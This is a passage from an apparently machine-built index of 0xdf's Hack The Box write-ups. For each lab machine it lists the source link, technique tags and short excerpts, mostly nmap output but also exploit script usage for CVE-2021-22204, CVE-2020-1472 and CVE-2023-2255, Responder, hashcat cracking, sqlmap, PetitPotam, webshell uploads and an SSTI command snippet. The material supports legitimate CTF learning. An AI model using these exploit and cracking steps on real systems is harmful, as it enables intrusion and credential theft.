- Techniques indexées : vulnlab, windows, feroxbuster, apache, xampp, net-ntlmv2, responder, wax
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-04 15:06 UTC`
  - `sudo uv run --script Responder.py`
  - `hashcat enox.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Upload Webshell`
  - `Now I’ll upload the webshell again, the same as above. It works:`
  - `finds three open TCP ports, SSH (22), HTTP (80), and RDP (3389):`
  - `Nmap scan report for <IP>`

## Mentor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/03/11/htb-mentor.html
- Techniques indexées : youtube, snmp, fastapi, flask, feroxbuster, snmp-brute, onesixtyone, snmpwalk
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-28 10:56 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-28 15:29 EST`
  - `The site could be running in a Docker container with very limited commands. I know that the host does have Python, so I’ll grab a one-liner from`
  - `and (serving it with Python) upload it to the container:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for api.mentorquotes.htb (<IP>)`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.94 seconds`

## Meta
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/06/11/htb-meta.html
- Techniques indexées : wfuzz, vhosts, feroxbuster, exiftool, composer, cve-2021-22204, command-injection, pspy
  - `python /opt/exploit-CVE-2021-22204/exploit-CVE-2021-22204.py`
  - `UNICORD: Exploit for CVE-2021-22204 (ExifTool) - Arbitrary Code Execution`
  - `UNICORD Exploit for CVE-2021-22204 (ExifTool) - Arbitrary Code Execution`
  - `python3 exploit-CVE-2021-22204.py -c <command>`
  - `python3 exploit-CVE-2021-22204.py -s <local-IP> <local-port>`
  - `python3 exploit-CVE-2021-22204.py -c <command> [-i <image.jpg>]`
  - `python3 exploit-CVE-2021-22204.py -s <local-IP> <local-port> [-i <image.jpg>]`
  - `python3 exploit-CVE-2021-22204.py -h`

## MetaTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/04/29/htb-metatwo.html
- Techniques indexées : wfuzz, php, wordpress, bookingpress, cve-2022-0739, sqli, sqlmap, john
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-21 18:09 EDT`
  - `I’ll edit the injection payload out, replacing it with a number:`
  - `sqlmap identified the following injection point(s) with a total of 68 HTTP(s) requests:`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `is anything), but then it has an XML body with an XXE attack payload. It will reach back to my server and try to load a`
  - `/opt/john/run/john`
  - `finds three open TCP ports, FTP (21), SSH (22), and HTTP (80):`
  - `Nmap scan report for <IP>`

## Minion
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/07/htb-minion.html
- Techniques indexées : windows, asp, aspx, iis, feroxbuster, webshell, wfuzz, ssrf
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-05 01:08 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-05 01:09 UTC`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.69 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.63 seconds`

## Mirage
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/11/22/htb-mirage.html
- Techniques indexées : netexec-hosts, netexec, nfs, dig, nslookup, nats, wireshark, claude
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-16 18:49 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-11-16 18:50 UTC`
  - `BloodHound-CE Docker`
  - `hashcat kerberoast.txt rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:{{ThisMachineIp}}:9999`
  - `hashcat mark.bbond.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `This next step is very tricky to find. BloodHound data does not show any outbound control (regardless of Python, RustHound, or SharpHound collector) for Mirage-Service$.`

## Mirai
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/18/htb-mirai.html
- Techniques indexées : raspberrypi, feroxbuster, plex, pihole, default-creds, deleted-file, extundelete, testdisk
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-13 20:32 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-13 20:34 UTC`
  - `finds six open TCP ports, SSH (22), DNS (53), HTTP (80 and 32400), and Universal Plug and Play (UPnP) (1877 and 32469):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 44.36 seconds`
  - `22/tcp open ssh OpenSSH 6.7p1 Debian 5+deb8u3 (protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Mischief
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/01/05/htb-mischief.html
- Techniques indexées : ipv6, snmp, snmpwalk, enyx, command-injection, hydra, filter, facl
  - `# Nmap 7.70 scan initiated Mon Jul 9 14:09:19 2018 as: nmap -vvv -sU -p- --min-rate 5000 -oA nmap/udp_initial <IP>`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-09 13:32 EDT`
  - `nmap/udp_initial.nmap |`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-09 14:15 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-09 14:47 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-09 14:48 EDT`
  - `I’ll show how I could have not worried about the creds and got RCE anyway, but for now, I have some creds from the python site that are worth trying. I did a targeted`
  - `I can also just get the creds from the command injection RCE, as long as I can avoid using the term “credentials”, as it is blacklisted. Simple wildcards get around that though:`

## Mist
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/10/26/htb-mist.html
- Techniques indexées : windows, active-directory, pluck-cms, cve-2024-9405, pluck-module, webshell, php, amsi
  - `with both an exe and a Python script. Given the tunnels, I’ll use the Python script. I’m going to run as root to avoid weird Python path /`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-21 15:46 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-21 15:50 EDT`
  - `This latest SharpHound is good with the BloodHound-CE edition. I’ll start it as a docker container using a single command:`
  - `bloodhound-1 | {"level":"info","time":"2024-10-23T20:32:49.411226832Z","message":"Reading configuration found at /bloodhound.config.json"}`
  - `to set the port the web interface runs on, as by default it wants 8080, which Burp already has on my system (alternatively, I could just close Burp).`
  - `proxychains python /opt/PetitPotam/PetitPotam.py`
  - `represents any character. Auto-detect hash mode finds two possible hash formats, and this one is 13400:`

## Moderators
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/11/05/htb-moderators.html
- Techniques indexées : feroxbuster, wfuzz, fuzz, crackstation, filter, burp, burp-repeater, upload
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-08-01 12:35 UTC`
  - `“e21cece511f43a5cb18d4932429915ed” looks like an MD5 hash. It’s 32 hexadecimal characters. To see if it’s a well known hash, I’ll throw it into`
  - `RCE via WebShell`
  - `If I try to upload a webshell, with something like`
  - `to Moderators by running a Python webserver in my directory with the Chisel binaries, and fetching it with`
  - `It looks like john keeps an SSH key in here. I’ll dump the value:`
  - `With the key, I can SSH as john:`
  - `~/keys/moderators-john john@<IP>`

## Monitored
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/05/11/htb-monitored.html
- Techniques indexées : nagios, nagiosxi, ldapsearch, snmpwalk, nagios-api, api-fuzz, feroxbuster, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-08 15:35 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-08 16:02 EDT`
  - `Searching for vulnerabilities, there are many references to a SQL injection vulnerability, CVE-2023-40931:`
  - `sqlmap identified the following injection point(s) with a total of 260 HTTP(s) requests:`
  - `finds five open TCP ports, SSH (22), HTTP (80), LDAP (389), HTTPS (443), and something unknown on 5667:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.91 seconds`

## Monitors
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/09/htb-monitors.html
- Techniques indexées : vhosts, wordpress, wpscan, wp-with-spritz, sqli, injection, exploit-db, password-reuse
  - `Start Python webserver, and send the payload from Burp. The webserver gets a hit:`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-21 15:13 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-21 15:15 EDT`
  - `Exploit SQLi –> RCE`
  - `trigger worked. I was set up with the request to do the SQL injection in one Burp Repeater window, and the trigger via`
  - `python3 rce.py`
  - `to access the page, but now with SSH I’ll use SSH port forwarding.`
  - `sudo wget https://jitpack.io/com/github/frohoff/ysoserial/master-SNAPSHOT/ysoserial-master-SNAPSHOT.jar -O /usr/local/bin/ysoserial`

## MonitorsThree
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/01/18/htb-monitorsthree.html
- Techniques indexées : ffuf, subdomain, feroxbuster, cacti, sqli, sqlmap, crackstation, cve-2024-25642
  - `to automate the injection. I’ll find a request in Burp with no injection and right click, “Copy to file”:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-27 17:33 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-27 17:35 EDT`
  - `sqlmap identified the following injection point(s) with a total of 75 HTTP(s) requests:`
  - `] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval`
  - `sqlmap identified the following injection point(s) with a total of 222 HTTP(s) requests:`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `That payload can be uploaded into Cacti and will drop the payload.`

## MonitorsTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/02/htb-monitorstwo.html
- Techniques indexées : ubuntu, cacti, cve-2022-46169, command-injection, metasploit, wfuzz, burp-repeater, burp
  - `Searching for “Cacti 1.2.22 exploit” identifies CVE-2022-46169, a command injection vulnerability in this version of Cacti:`
  - `dir=/var/lib/docker/overlay2/l/756FTPFO4AE7HBWVGI5TXU76FU:/var/lib/docker/overlay2/l/XKE4ZK5GJUTHXKVYS4MQMJ3NOB:/var/lib/docker/overlay2/l/`
  - `/lib/docker/overlay2/l/6TLSBQSLTGP74QVFJVO2GOHLHL:/var/lib/docker/overlay2/l/OOXBDBKU7L25J3XQWTXLGRF5VQ:/var/lib/docker/overlay2/l/FDT56KIE`
  - `dir=/var/lib/docker/overlay2/l/4Z77R4WYM6X4BLW7GXAJOAA4SJ:/var/lib/docker/overlay2/l/Z4RNRWTZKMXNQJVSRJE4P2JYHH:/var/lib/docker/overlay2/l/`
  - `/lib/docker/overlay2/l/DGNCSOTM6KEIXH4KZVTVQU2KC3:/var/lib/docker/overlay2/l/QHFZCDCLZ4G4OM2FLV6Y2O6WC6:/var/lib/docker/overlay2/l/K5DOR3JD`
  - `UUTK22RT7W:/var/lib/docker/overlay2/l/G4B75MXO7LXFSK4GCWDNLV6SAQ:/var/lib/docker/overlay2/l/FRHKWDF3YAXQ3LBLHIQGVNHGLF:/var/lib/docker/over`
  - `N2:/var/lib/docker/overlay2/l/7IGVGYP6R7SE3WFLYC3LOBPO4Z:/var/lib/docker/overlay2/l/67QPWIAFA4NXFNM6RN43EHUJ6Q,upperdir=/var/lib/docker/ove`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-28 18:00 EDT`

## Monteverde
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/13/htb-monteverde.html
- Techniques indexées : windows, active-directory, smb, smbclient, smbmap, rpc, rpcclient, crackmapexec
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-18 17:06 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-18 17:08 EST`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.45 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Multimaster
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/19/htb-multimaster.html
- Techniques indexées : wfuzz, waf, filter, unicode, sqlmap, tamper, hashcat, crackmapexec
  - `python /opt/CVE-2020-1472/cve-2020-1472-exploit.py MULTIMASTER <IP>`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2020-03-30 18:32 GMT Daylight Time`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2020-03-30 18:34 GMT Daylight Time`
  - `] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval`
  - `sqlmap identified the following injection point(s) with a total of 258 HTTP(s) requests:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.30 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`

## Napper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/05/04/htb-napper.html
- Techniques indexées : windows, iis, subdomain, ffuf, hugo, feroxbuster, burp, burp-repeater
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-26 17:13 EDT`
  - `To upload this to Napper, I’ll base64 encode it:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.69 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 21.29 seconds`
  - `with a base64 encoded Dotnet executable as the`
  - `(shown in Burp Repeater):`

## Nest
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/06/htb-nest.html
- Techniques indexées : smb, smbmap, smbclient, crypto, vb, visual-studio, dnspy, dotnetfiddle
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-25 16:34 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-05 12:55 EDT`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.43 seconds`
  - `scripts/nmap-tcpscripts <IP>`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Netmon
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/06/29/htb-netmon.html
- Techniques indexées : ftp, password-reuse, prtg, command-injection, psexec-py, oscp-plus-v1, oscp-plus-v2
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-02 14:01 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-04 14:20 EST`
  - `Nmap scan report for <IP>`
  - `445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds`
  - `Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.79 seconds`
  - `Command Injection`

## Networked
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/11/16/htb-networked.html
- Techniques indexées : apache, dirsearch, php, upload, webshell, filter, command-injection, sudo
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-24 15:00 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-08-24 15:01 EDT`
  - `Upload Webshell`
  - `shows ssh (tcp 22) and http (tcp 80) open:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 15.36 seconds`

## Nibbles
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/06/30/htb-nibbles.html
- Techniques indexées : meterpreter, sudo, cve-2015-6967, oscp-like-v2, oscp-like-v1
  - `. There’s a Metasploit exploit for it, but it’s also easy to do without MSF, so I’ll show both. The privesc involves abusing`
  - `An initial nmap scan showed only web/http (80) and ssh (22):`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-08 19:10 EST`
  - `provides a good write up of CVE-2015-6967, and how to exploit it.`
  - `nmap/initial <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Nineveh
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/22/htb-nineveh.html
- Techniques indexées : vhosts, gobuster, phpinfo, bruteforce, phpliteadmin, sql, sqlite, searchsploit
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-10 20:19 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-10 20:21 EDT`
  - `describes how to exploit phpLiteAdmin to get RCE using the following steps:`
  - `from 2011 about how LFI + PHPINFO = RCE. First, PHP has to be configured with`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.52 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Nocturnal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/16/htb-nocturnal.html
- Techniques indexées : ubuntu, feroxbuster, idor, command-injection, burp, burp-repeater, password-reuse, crackstation
  - `CVE-2024-53720 as an SSRF could be interesting, but I’ll start with CVE-2023-46818 as it mentions “PHP code injection” which can be execution.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-12 20:44 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-12 20:45 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-12 20:57 UTC`
  - `I’ll add those two values along with a command injection payload in the`
  - `CVE-2023-46818 [Exploit Script]`
  - `Usage: python cve-2023-46818.py <URL> <Username> <Password>`
  - `This exploit writes a webshell to the target and then enters a`

## Node
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/08/htb-node.html
- Techniques indexées : express, nodejs, feroxbuster, crackstation, john, source-code, password-reuse, bof
  - `functions. I’ll go simple, and just write a Python script that outputs the exploit buffer.`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-30 10:58 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-30 10:59 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-30 11:05 EDT`
  - `john myplace.backup.zip.hash`
  - `sprintf("/usr/bin/base64 -w0 /tmp/.backup"..., "/usr/bin/base64 -w0 %s", "/tmp/.backup_256501908") = 42`
  - `That looks like a buffer overflow.`
  - `Python3 is weird about printing a buffer of bytes (without`

## NodeBlog
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/01/10/htb-nodeblog.html
- Techniques indexées : uhc, youtube, python, feroxbuster, nodejs, nosql-injection, payloadsallthethings, xxe
  - `does a nice job writing up the path to exploit node-serialize. The example payload they give is:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-09 13:30 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-09 13:33 EST`
  - `Auth Bypass Via NoSQL Injection`
  - `Testing for NoSQL injection is a bit trickier than some of the simple checks for SQL injection. PayloadsAllTheThings has a`
  - `The auth bypass was all I need from this NoSQL injection, but I can also dump out the usernames and passwords from the database. I’ll show this in`
  - `, which is likely the cookie. Looking at the cookie, it’s clearly URL encoded JSON:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`

## Noter
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/09/03/htb-noter.html
- Techniques indexées : ftp, python, flask, flask-cookie, flask-unsign, feroxbuster, wfuzz, source-code
  - `That cookie kind of looks like a JWT, but pasting it into JWT.io doesn’t look right:`
  - `finds three open TCP ports, FTP (21), SSH (22) and Python-hosted HTTP (5000):`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-03 17:01 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-03 17:02 UTC`
  - `Regardless of which way I got a cookie for blue, replacing the current cookie in Firefox dev tools and then reloading`
  - `to get command injection. But there still is an unintended command injection here (I’ll look at it`
  - `There’s a payload an attacker can put in the passed in markdown that will result in RCE.`
  - `wget https://www.exploit-db.com/raw/1518`

## Nunchucks
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/02/htb-nunchucks.html
- Techniques indexées : uhc, wfuzz, vhosts, feroxbuster, ssti, express, express-nunchucks, capabilities
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-22 13:44 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-10-22 13:49 EDT`
  - `After wasting some time trying to get the server to connect to me, I tried a server-side template injection payload:`
  - `return global.process.mainModule.require('child_process').execSync('chmod 600 /home/david/.ssh/authorized_keys')`
  - `found three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Object
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/28/htb-object.html
- Techniques indexées : uni-ctf, iis, windows, feroxbuster, wfuzz, jenkins, cicd, firewall
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-26 21:40 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-26 21:41 UTC`
  - `You could actually set an SPN for Maria and kerberoast it. You had to provide Smith's credential object but the hash was not crackable anyways :( . You can find how I did it here`
  - `Warning: [Invoke-RevertToSelf] Reverting token impersonation and closing LogonUser() token handle`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.55 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Obscurity
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/09/htb-obscurity.html
- Techniques indexées : python, gobuster, dirsearch, wfuzz, python-injection, command-injection, code-analysis, crypto
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-11-30 14:05 EST`
  - `Now to prove this on Obscurity, I’ll try to write a payload to test this exploit. Since I don’t think I’ll see the results of the run, I’ll try to`
  - `Now I’ll use Python to server this, and have my injection just use`
  - `file, and checks each hash against the hash of the input password. On success, it sets`
  - `Python always tries to load libraries from the directory containing the main file first, before checking the Python directories. So if I create a`
  - `There’s a privesc here that I showed (in poor detail) as a patched privesc on`
  - `shows two ports open, SSH (22) and HTTP (8080):`
  - `Nmap scan report for <IP>`

## October
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/26/htb-october.html
- Techniques indexées : webshell, ubuntu, linux, bof, exploit, upload, aslr, aslr-bruteforce
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-08 16:27 EST`
  - `Upload Filter Bypass`
  - `I’ll upload a simple webshell,`
  - `Seg fault is a good indications that I should look into a buffer overflow.`
  - `I’m going to overflow such my buffer goes [JUNK] + SYSTEM (ret address overwrite) + EXIT (next return address) + “/bin/sh” (args).`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.54 seconds`

## Office
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/06/22/htb-office.html
- Techniques indexées : windows, netexec, joomla, feroxbuster, cve-2023-23752, kerbrute, pcap, wireshark
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-13 12:40 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-13 14:49 EDT`
  - `on just this challenge back from 2020. The quick version is that I can create a Hashcat hash from this`
  - `hashcat ./tstark.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `A[Write access as web_account]-->B(<a href='#via-cve-2023-2255'>CVE-2023-2255</a>);`
  - `python CVE-2023-2255.py`
  - `I’ll host a copy on my Python webserver and upload it:`
  - `Nmap scan report for <IP>`

## Olympus
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/09/22/htb-olympus.html
- Techniques indexées : zone-transfer, xdebug, aircrack-ng, 802-11, ssh, port-knocking, docker, cve-2018-15473
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-21 05:48 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-21 05:50 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-21 05:49 EDT`
  - `But for a more direct path to RCE / shell, we can take the manual route. If you add a cookie`
  - `To demonstrate the script, I’ll start with an nmap showing ssh on 22 filtered:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-21 21:15 EDT`
  - `And check nmap again… ssh is open:`
  - `nmap/alltcp <IP>`

## Omni
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/01/09/htb-omni.html
- Techniques indexées : windows-iot-core, sirep, sireprat, powershell-credential, secretsdump, penglab, hashcat, chisel
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-23 14:29 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-23 14:30 EDT`
  - `<OutputStreamResult | type: 11, payload length: 584, payload peek: ' Volume in drive C is MainOS Volume Serial Numbe'>`
  - `<ErrorStreamResult | type: 12, payload length: 4, payload peek: ''>`
  - `<OutputStreamResult | type: 11, payload length: 71, payload peek: '$Reconfig$DataProgram FilesPROGRAMSSystemD'>`
  - `<OutputStreamResult | type: 11, payload length: 163, payload peek: 'D50.campD65.campGraphics.gmmpMediaSim.gmmp'>`
  - `<OutputStreamResult | type: 11, payload length: 39, payload peek: 'The command completed successfully.'>`
  - `<OutputStreamResult | type: 11, payload length: 40, payload peek: 'The operation completed successfully.'>`

## OneTwoSeven
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/08/31/htb-onetwoseven.html
- Techniques indexées : sftp, tunnel, ssh, chroot, vim, crackstation, php, webshell
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-04 08:10 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-04 08:13 EDT`
  - `The password is the first 8 characters of the md5 of the users IP. Nice. What about that base64? It’s not in the base64 of the IP address:`
  - `SSH has multiple channels such as shell, exec, forwards, SFTP. And each is independent. In this case, it looks like ssh is blocked:`
  - `Username ots-admin and password hash. The hash breaks in crackstation as Homesweethome1:`
  - `Just because SSH shell is blocked, it is still possible that I can initiate a port forward over the SSH connection. To do this, I’ll start`
  - `I’ll use the “Browse” button to pick a simple php webshell, and then (with Burp in place), hit “Submit Query”. Unfortunately, it returns a 404:`
  - `shows two open ports, ssh (tcp 22) and http (tcp 80):`

## OnlyForYou
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/08/26/htb-onlyforyou.html
- Techniques indexées : ffuf, subdomain, flask, ubuntu, source-code, file-read, directory-traversal, burp
  - `function to get the source for another site. In that source, I’ll identify a command injection vulnerability, and figure out how bypass the filtering with a misunderstanding of the`
  - `function. Exploiting this returns a shell. I’ll pivot to the next user by abusing a Cypher Injection in Neo4J, and then escalate to root by exploiting an unsafe sudo rule with pip.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-23 18:50 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-23 18:51 EDT`
  - `ssh john@only4you.htb`
  - `john’s creds work for john on Gogs as well:`
  - `, upload, set the repo public (there’s a cron constantly resetting that), and run the command as john:`
  - `OnlyForYou is about exploiting Python and Neo4J. I’ll start by exploiting a Flask website file disclosure vulnerability due to a misunderstanding of the`

## Oouch
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/01/htb-oouch.html
- Techniques indexées : oauth, ftp, vsftpd, vhosts, csrf, gobuster, api, ssh
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-29 14:12 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-29 14:15 EST`
  - `curl http://authorization.oouch.htb:8000/oauth/token/`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2020-03-14 16:10 CET`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2020-03-14 16:09 CET`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2020-03-14 19:08 CET`
  - `). It does have Python, which is useful. I moved files by base64 encoding them on my host (`
  - `print(curl(args.mode.lower(), args.uwsgi_addr, payload, '/testapp'))`

## OpenAdmin
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/02/htb-openadmin.html
- Techniques indexées : gobuster, opennetadmin, searchsploit, password-reuse, webshell, ssh, john, sudo
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-18 12:07 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-01-18 12:57 EST`
